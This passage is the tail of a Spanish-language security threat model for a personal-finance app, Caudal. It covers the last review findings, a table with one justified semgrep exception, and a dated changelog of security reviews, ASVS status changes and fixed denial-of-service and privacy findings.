de uno real; sustituido por otro claramente inventado antes de publicar la rama. S8-M1 y S8-M2 (medios): comparar textos no tenía
un tope total; SUB-D11. S8-M3 (medio): cinco pulsaciones con el proveedor caído ponían en espera a la tarea diaria; varios fallos
de un día cuentan como uno. S8-B1 (bajo): la petición de tipos de cambio de la tarea no se reservaba. S8-B2 (bajo): la primera
pulsación del día no reserva nada; es así a propósito y el manual lo dice. S8-B3 (bajo): la lista de preguntas no tenía tope.
Corregidos o documentados todos.

## 9. Excepciones a las herramientas de seguridad

Formato: herramienta, regla/ID, fichero, motivo, aprobada por, fecha de revisión.

| Herramienta | Regla | Fichero | Motivo | Aprobada | Revisión |
| --- | --- | --- | --- | --- | --- |
| semgrep | `python.lang.security.audit.regex-dos.regex_dos` | `app/i18n/catalog.py` (`_LANG_ITEM`) | Entrada acotada (cabecera ≤ 256 caracteres, ≤ 20 elementos) y patrón sin ambigüedad (cada repetición empieza por `-`); se aplica con `fullmatch` | agente `seguridad`, 2026-12-21 (F5-B1) | 2027-06-21 |

## 10. Historial

| Fecha | Cambio |
| --- | --- |
| 2026-12-19 | Versión de la fase 0: DFD, STRIDE por componente, ASVS 4.0.3 L2, CI de seguridad, cabeceras y CSP, decisiones abiertas |
| 2026-12-19 | Alineación con SPEC, IMPORT_PROFILES v1 y DECISIONS: tablas en inglés (`audit_log`, `import_batch`, `import_profile.status`, `price.needs_review`, `user_session`, `setting`), rutas de módulo de SPEC §8 en semgrep y CODEOWNERS, comparaciones literales de v1 (`equals`/`starts_with`/`contains`/`empty`), `formats.date` como lista de 1 a 4, CSRF HMAC sin estado, solo `GET`/`POST`, roles `admin`/`viewer` con D-07 como alternativa abierta. Más tarde, ese mismo día: niveles de 3.2.4 y 7.3.3 y lista de eliminados verificados contra el texto oficial; excepción de red para Supervisor; `/tmp` como excepción de solo lectura; REP-I2 reformulado; CSP sin `'self'` en `style-src`; ignores de ruff para `demo/` |
| 2026-12-20 | Decisiones del mantenedor: D-01 y D-04 aprobadas; D-02 (TOTP) y D-03 (exportación cifrada) rechazadas, con desviaciones de ASVS 4.3.1, 6.1.1, 6.1.3 y 8.3.7 registradas en §7.1 y compensaciones (AUT-S7, LCE-I3); D-06 TLS opcional con sub-modos del modo independiente (§6.2) y propuesta D-14 para el caso sin TLS; D-09 perfiles comunitarios (§4.12); D-11 tres niveles `admin`/`viewer`/`guest`, `panel_admin: false` y autorización siempre en Caudal (ING-E1, ING-E3, ING-I1, WEB-E2, WEB-E3, WEB-I4), con D-15 para detectar administradores de HA y SUP-3 si se usa la API de Core. Nuevas funcionalidades: ingresos y gastos con reglas literales (§4.13), descarga diaria de precios con proveedores enchufables y claves de API (PRE-E2, PRE-I2, PRE-I3, PRE-S1, PRE-T4, PRE-D2, PRE-T5), `kind: prices` (PER-T4), importador de Portfolio Performance opcional, MQTT frente a `guest` (MQT-I3). §8 dividida en decisiones resueltas, abiertas nuevas (D-14 a D-19) y riesgos residuales (R-11 a R-17). Reglas semgrep nuevas y CI de perfiles comunitarios |
| 2026-12-20 | Alineación con SPEC actualizada: nivel `guest` (antes `limited`), tabla `ha_user`, `/data/provider_keys.json`, `user.role_change`; §6.2 con los modos `CAUDAL_TLS` de SPEC §9.2 (`off`, `proxy`, `cert`, `self-signed`) y amenazas TLS-S1 a TLS-S3 y TLS-I1; sin modo HTTP en la LAN (D-14 b solo como alternativa; se retiran sus desviaciones de §7.1). Cubiertas las 12 amenazas de SPEC §14.1: ING-S3 (token `claim`), SUP-3 como vía `ha_api` (D-15 c), PRE-T4 ampliada (candidatos mostrados en pantalla, regex de `provider_symbol` de SPEC), PRE-T6 (más hosts y CSV), COM-T3 (`ref` del catálogo como ruta), COM-T2 (envenenamiento del catálogo), MQT-I3 (sensores de ahorro). Límites más restrictivos que SPEC, anotados: caché de administrador de HA ≤ 5 min y degradación si la consulta falla (ING-E3), ≤ 500 reglas (INC-D1), muestras comunitarias solo de texto (COM-I2, D-21), portada sin fecha de última importación (WEB-I4, D-20), resolución de identificadores solo con el primer proveedor (D-19), HSTS también en `proxy`. D-15 reordenada (a opción del add-on, recomendada; b `claim`; c `ha_api`) |
| 2026-12-20 | Respuestas del mantenedor: D-15 resuelta (a), administradores iniciales por la opción `admins` del add-on y niveles asignados en la app; `claim` y `ha_api` descartadas (ING-S3, SUP-3 y R-14 no aplican; sin `homeassistant_api` ni acceso a la API de Core; DFD y §3 sin Core); nueva ING-E4 (promoción indebida a `admin` y suplantación de un nombre de `admins`). D-14 resuelta (a), sin modo HTTP para la LAN ni `CAUDAL_INSECURE_HTTP`. Salida a proveedores aprobada: ISIN/ticker, `provider_symbol` y, si se exige, clave de API (PRE-I1). Perfiles del mantenedor o derivados de `private/` no admitidos; sí los de otros contribuidores (D-17). D-16 a D-21 resueltas según recomendación; riesgos residuales aceptados según la recomendación por defecto |
| 2026-12-20 | Revisión de cierre de la fase 3 (agente `seguridad`): estado de SUB-* y COM-* en §4.1 y §4.12; nueva SUB-D5 (ReDoS y coste superlineal con contenido del fichero en el proceso padre), abierta con un hallazgo alto en `readers/sniff.py` y uno medio en el asistente; falta `CODEOWNERS` (COM-I1); R-10 ampliado (el proceso lector conserva acceso a `/data` y red); estados de ASVS 1.5.2, 1.11.2, 1.14.1, 5.1.2, 5.2.2, 5.3.9, 5.3.10, 5.5.2, 5.5.3, 8.1.2, 12.1.2, 12.2.1, 12.3.1, 12.3.2 y 14.2.6 |
| 2026-12-20 | Segunda revisión de la fase 3 (agente `seguridad`, commit `1587f29`): A-1, M-1, M-2, B-1, B-5, B-6, B-7 y B-8 cerrados; CODEOWNERS presente (COM-I1); vista previa `trial`, `price_replaced` y reversión de PP revisados; pendientes bajos: fallo abierto latente de `_require_verified` con `profile_id` nulo, reutilización de identificadores de `account`/`institution` y extensiones de REP-I2 |
| 2026-12-20 | Revisión de la fase 4, posiciones y conciliación (agente `seguridad`, `17aea51..1682284`): §8.4 con F4-A1 (condición de carrera entre la comprobación y la escritura en la apertura y el ajuste, que bloquea la integración), F4-M1, F4-M2 y F4-B1 a F4-B5; la marca `W_OPENING_COST_ESTIMATED` no se puede falsificar desde ficheros |
| 2026-12-20 | Segunda revisión de la fase 4 (agente `seguridad`, commit `c35a085`): F4-A1, F4-M1, F4-M2 y F4-B1 a F4-B5 verificados; nuevos F4-B6 (baja, divisa editable en un movimiento de conciliación) y F4-I1 y F4-I2 (informativos); sin hallazgos que bloqueen |
| 2026-12-20 | Revisión de la fase 4b, ingresos, gastos y ahorro (agente `seguridad`, `1c9018e..d19313a`): §8.5 con F4b-M1 (anulaciones de categoría con coste cuadrático dentro del bloqueo de escritura), F4b-B1 a F4b-B5 e informativos; `caudal.no-sensitive-log` exime literales y nombres `*_id(s)` (tests de la regla ampliados); sin hallazgos que bloqueen |
| 2026-12-20 | Segunda revisión de la fase 4b (agente `seguridad`, commit `91d2ba2`): F4b-M1, F4b-B1, F4b-B2, F4b-B3, F4b-B5, F4b-I1 y F4b-I2 corregidos, F4b-B4 abierto; rutas actualizadas a `app/cashflow/`; nuevos F4b2-M1 (enmascarado de IBAN desalineado por mayúsculas de varios caracteres, desde la fase 3), F4b2-B1 (memoria de la caché de `preview_rows`), F4b2-B2 (sustitutos en valores de regla) e informativos; regla semgrep `caudal.no-sensitive-log-flow` (modo taint); sin hallazgos que bloqueen |
| 2026-12-21 | Revisión de la fase 5 (agente `seguridad`, `e3d32ef..b86b0e8`): §8.6 con F5-M1 (retardo de inicio de sesión no atómico y memoria de argon2 sin límite), F5-M2 (root procesa `/data` en el add-on), bajos F5-B1 a F5-B13 e informativos; reglas semgrep `caudal.require-level` ampliada y `caudal.identity-headers-only-at-edge` nueva; excepción de §9 para `regex_dos` en `app/i18n/catalog.py`; sin hallazgos que bloqueen |
| 2026-12-21 | Cierre del criterio 2 de la fase 6 (ASVS L2): todas las filas aplicables de §7 pasan a cumplido, manual o desviación aceptada, salvo las de publicación del CI (1.14.2, 1.14.3, 10.3.1, 14.1.1, 14.1.4, 14.2.1, 14.2.4, 14.2.5: en curso). Código nuevo: aviso por usuario del cambio o restablecimiento de contraseña (2.2.3, 2.5.5), casilla de mostrar contraseña (2.1.12), `python -m app.cli` con `reset-password` y `revoke-sessions` (2.5.3, 2.5.6; SPEC n.º 22), `Content-Disposition: attachment` en las respuestas JSON (14.4.2), `docs/OPERATIONS.md` (1.6.3); pruebas de TLS saliente (1.9.2, 9.2.x), de validación estricta de cuerpos (1.5.3, 5.1.3), de ausencia de código dinámico y de ficheros subidos nunca servidos (5.2.4, 12.3.5, 12.5.2). Nueva desviación 9.2.4 (§7.1, R-18) |
| 2026-12-21 | Estados ASVS de la fase 5 (revisor I7): cumplido con código y test citados, pendientes de la fase 6 por falta de código, test o documentación (2.1.12, 2.2.3, 2.3.1, 2.5.5, 5.1.1, 7.1.3, 7.2.2, 8.1.2, 8.3.3, 8.3.8, 9.1.3, 13.1.5, 13.2.5, 14.1.3, 14.1.4, 14.2.5, 14.3.3, 14.4.1, 14.4.2, 14.5.3, 1.6.3); AUT-S1 y AUT-S7 con el diseño de retardos del revisor I6 (en memoria por (cuenta, IP) y por IP, persistente por cuenta tras 20 fallos en 1 h, hasta 15 min, sin bloqueo permanente, respuestas idénticas para cuentas inexistentes) |
| 2026-12-21 | Revisión delta sobre `fe100d9` (agente `seguridad`): §8.6.1 con F5d-M1 (exponentes enormes en JSON con `Decimal` bloquean el bucle de eventos), F5d-B1 a F5d-B3 e informativos; ASVS 2.2.1, 2.3.1, 5.1.1, 7.1.3, 7.2.2, 8.1.2, 8.3.3, 8.3.8, 9.1.3, 13.1.5, 13.2.5, 14.4.1 y 14.5.3 pasan a cumplido con código y test citados; AUT-S1 anota F5d-B1 |
| 2026-12-21 | Cadena de suministro del CI (fase 6): herramientas `uvx` sustituidas por instalaciones con hash (`.github/tools/`) y binario fijado de actionlint; `dependabot.yml` y `nightly.yml` nuevos; filas 14.1.1, 1.14.3, 14.1.4, 14.2.1, 14.2.4 y 14.2.5 a cumplido y 1.14.2 y 10.3.1 a desviación temporal por repositorio privado (firma keyless solo con repositorio público) |
| 2026-12-22 | Revisión de 0.1.0.dev1 (agente `seguridad`, cambios sin confirmar y `29fb11a..97f30ce`): §8.8 con F7-M1 (perfil AppArmor con `file,`: `/dev/shm` y `/var/tmp` escribibles y ejecutables, `m` sin denegar), F7-M2 (atributos de `price_alert` y activación por defecto), F7-B1 a F7-B3 e informativos; sin hallazgos que bloqueen |
| 2026-12-22 | Revisión de 0.1.0.dev2 (agente `seguridad`, `origin/main..d4ee9de` y cambios sin confirmar): §8.9 con F8-A1 (alto, bloquea: coste cuadrático de `find_matches` en el proceso web, también en la confirmación dentro de `BEGIN IMMEDIATE` y en la pantalla para `viewer`), F8-B1 a F8-B4 e informativos; amenazas nuevas SUB-D6, LCE-I5, INC-T3 (conversión masiva por error), INC-T4 (propuestas falsas por coincidencia de importes), INC-T5 (claves manipuladas y carreras) e INC-E2 (niveles) |
| 2026-12-22 | Revisión de 0.1.0.dev3 (agente `seguridad`, `43096a0` y cambios sin confirmar): §8.10 sin hallazgos críticos ni altos; F9-M1 (coste O(grupos × meses) y O(grupos × historial) de «fijos y variables», 13,3 s con 100 000 movimientos), F9-B1 a F9-B3 (cargas sin acotar antes de los topes, revalidación de enlaces por clave dentro de `BEGIN IMMEDIATE`, semgrep bloqueante en `xlsx_writer.py`) e informativos F9-I1 a F9-I4; amenazas nuevas WEB-T6 (textos en el SVG del Sankey), LCE-T4 (XLSX propio), LCE-I6 (exportación por `viewer`, riesgo aceptado), INC-D2 (coste de informes y previsión), INC-I3 (claves de contraparte), INC-T6 (previsión aceptada por error) e INC-E3 (niveles de `/reports*`, `/forecast*` y las 308) |
| 2026-12-22 | Revisión de 0.1.0.dev4 (agente `seguridad`, cambios sin confirmar sobre `25ebcab`): §8.11 sin hallazgos críticos ni altos; F10-M1 (CPU de buscar y reemplazar cobrada por celdas y no por caracteres), F10-M2 (`BEGIN IMMEDIATE` de 6,7 s por edición con 99 000 filas, por encima de `busy_timeout`), F10-M3 (la protección al copiar deja pasar `-1+…`; requiere cambiar SPEC §6.7.7), F10-B1 a F10-B4 (deshacer y rehacer por encima del límite de cuerpo, `U+007F`, recomendación `secure_delete=ON` y `wal_checkpoint(TRUNCATE)`, espacios iniciales al copiar) e informativos; amenazas nuevas SUB-T8, SUB-D7, SUB-T9 y LCE-I7 (SPEC §14.1 n.º 17 a 20) |
| 2026-12-22 | Revisión de 0.1.0.dev6 (agente `seguridad`, cambios sin confirmar sobre `e5458e9`): §8.12; F11-A1 (alto, bloquea: recorrido O(N²) sin cobrar del cubo de valor en `_Search._pairs`, 25,6 s con 20 000 patas, alcanzable por `viewer` en `/transfers/candidates` y dentro de `BEGIN IMMEDIATE` al confirmar), F11-B1 a F11-B3 (análisis de índices en el bucle de eventos, `csv.field_size_limit` global, `downgrade` de 0011 que vacía categorías) e informativos F11-I1 a F11-I3 |
| 2026-12-23 | Segunda revisión de 0.1.0.dev6 (agente `seguridad`): F11-A1 (25,6 s → 0,38 s con el mismo script), F11-B1 a F11-B3, F11-I1 y F11-I3 corregidos; nuevo F11-B4 (bajo: el lector CSV de importación ya no fija `field_size_limit`); sin hallazgos que bloqueen |
| 2026-12-24 | Primera ronda de auditoría de 1.0.0rc3 (sin hallazgos altos ni críticos): coste de `/interest/list`, invalidación de cachés por accesos fallidos, retención de las copias previas a migrar (CON-I4), auditoría de la comprobación con el banco repetida, entradas que daban 500, claves perdidas (CON-I3), espacio antes de migrar, permisos de `pre-migration/` y `snapshot/`, «sugerida» decidida en el servidor; corregidos |
| 2026-12-24 | Segunda ronda de auditoría de 1.0.0rc3 (sin hallazgos altos ni críticos): sesiones vivas tras aceptar claves nuevas, `snapshot/` heredada, carpeta ilegible que impedía arrancar, `-wal` tras el borrado total, exención de ajustes demasiado amplia, rutas de acceso que vaciaban el resumen, reintento del borrado de copias, aviso de claves nuevas, coste de asignar en la bandeja y ajustes internos en la exportación; corregidos |
| 2026-12-24 | Tercera ronda de auditoría de 1.0.0rc3 (sin hallazgos críticos, altos ni medios): §8.13; filas INC-D3, INC-T7 e INC-T8 |
| 2026-12-24 | Cuarta ronda de auditoría de 1.0.0rc3 (sin hallazgos críticos, altos ni medios): §8.13 |
| 2026-12-24 | Quinta ronda de auditoría de 1.0.0rc3 (sin hallazgos críticos, altos ni medios): §8.13 |
| 2026-12-27 | Revisión de la etapa 3 de la 1.1 (agente `seguridad`): E3-A1 (alto: coste cuadrático por pagador en `_yearly_anchors` y `_usually_single`, repetido por cada pantalla), E3-M1 (medio: series × partidas) y E3-B1 (bajo: la regla propia de semgrep contra `float` saltaba con el texto de un `Decimal`); segunda vuelta: E3-B2 (bajo: tope de parejas sin aviso) y E3-B3 (bajo: un recorrido fuera del tope); corregidos los cinco. Tercera vuelta: E3-M2 y E3-M3 (medios: parejas de un mismo pagador sin tope, y un recorrido por partida), E3-B4 (bajo: orden de series fuera del tope), E3-B5 (bajo: líneas del presupuesto borradas sin auditoría) y E3-B6 (bajo: caracteres de dirección en una lista), corregidos. Cuarta vuelta: E3-B7 (bajo: series descartadas fuera del tope con «A qué sustituye»), corregido. Fila nueva SUB-D9 |
| 2026-12-28 | Revisión de la etapa 4 de la 1.1 (agente `seguridad`): E4-A1 (alto, privacidad: un valor de ejemplo no era inventado; sustituido antes de publicar la rama), E4-M1 (medio: reparto con ventas sin tope ni memoria), E4-M2 (medio: precio casi cero en `_listed_order`) y E4-B1 (bajo: el límite de la carga de históricos no era el declarado); corregidos los cuatro. Segunda vuelta: E4-B2 (bajo: peticiones en espera del cerrojo; tope bajado a 25 y anotado como residual) y E4-B3 (bajo: un fichero con demasiadas filas se tomaba por desconocido), corregido. Fila nueva SUB-D10 |
| 2026-12-28 | Revisión de la etapa 5 de la 1.1 (agente `seguridad`): E5-M1 (medio: una copia preparada de 17 MB agotaba la memoria antes de rechazarse), E5-B1 (bajo: corregido al integrar), E5-B2 (bajo: la caducidad de la contraseña inicial solo se miraba al abrir la copia), E5-B3 (bajo: un `provider_keys.json` con una fecha que no lo es, o que es una carpeta, daba un error 500), E5-B4 (bajo: la restauración se anotaba como `system`) y E5-B5 (bajo: la vista previa no enseñaba a todos los administradores); corregidos. Filas nuevas BAK-D2 y BAK-R1. Segunda vuelta: arranques sin fin por falta de memoria, textos largos fuera de usuarios y ajustes, y copia que empieza durante el borrado total; corregidos. Filas nuevas BAK-D3 y BAK-I4 |
| 2026-12-28 | Revisión de cierre de la 1.1 (agente `seguridad`): S6-M1 (medio) y S6-B2 a S6-B4 (bajos), corregidos; §8.14 nuevo, R-27 a R-30 nuevos y siete filas de §8.3 al día |
| 2026-12-28 | Revisión de la 1.1.1 (agente `seguridad`): S7-M1 a S7-M4 (medios) y S7-B1 a S7-B4 (bajos), corregidos; §8.15 nuevo |
| 2026-12-30 | Revisión de la 1.1.2 (agente `seguridad`): S8-A1 (alto, privacidad de un texto de prueba), S8-M1 a S8-M3 (medios) y S8-B1 a S8-B3 (bajos), corregidos o documentados; §8.16 y SUB-D11 nuevos |
